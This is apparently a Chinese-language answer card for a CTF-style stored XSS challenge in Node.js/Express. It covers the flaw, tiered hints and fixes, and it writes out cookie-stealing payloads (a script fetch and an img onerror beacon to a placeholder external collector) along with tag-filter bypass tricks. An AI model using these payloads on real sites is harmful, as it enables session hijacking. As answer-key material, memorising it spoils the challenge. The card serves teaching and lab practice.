# xss-node-express 存储型XSS（Node.js / Express）

> 依据：`meta.json`（category=XSS，difficulty=medium，hint=留言会被保存并展示给管理员，构造脚本让管理员访问时带回敏感信息）。

- 漏洞点：留言写入数据库，渲染页面时未转义直接拼 HTML；管理员 bot 会带 Cookie（含 flag 或敏感信息）访问留言列表页。
- 预期解法：提交 `<script>fetch('/api/notes?c='+document.cookie)</script>`（把 Cookie 存回自己可见的地方），或用 `<img src=x onerror="fetch('http://你的收集地址/?c='+document.cookie)">`；没有外网收集点时优先打回同源的留言接口，再自己查看。
- 常见错误：
  1. 用了 `javascript:` 或 `onclick` 之类需要用户交互的写法，bot 不会点；
  2. 标签被过滤 → 换 `<img onerror>`、`<svg onload>`、大小写/双写绕过；
  3. 外带地址用了 bot 访问不到的地址；
  4. 提交后没等管理员 bot 访问就急着提交 flag。
- 分级提示要点：L1 "你的输入最后会出现在谁的浏览器里？"；L2 点出脚本要自动执行并把 cookie 带回来；L3 总结。
- 修复建议：输出转义/模板引擎自动转义；CSP；Cookie 加 HttpOnly；富文本白名单过滤。
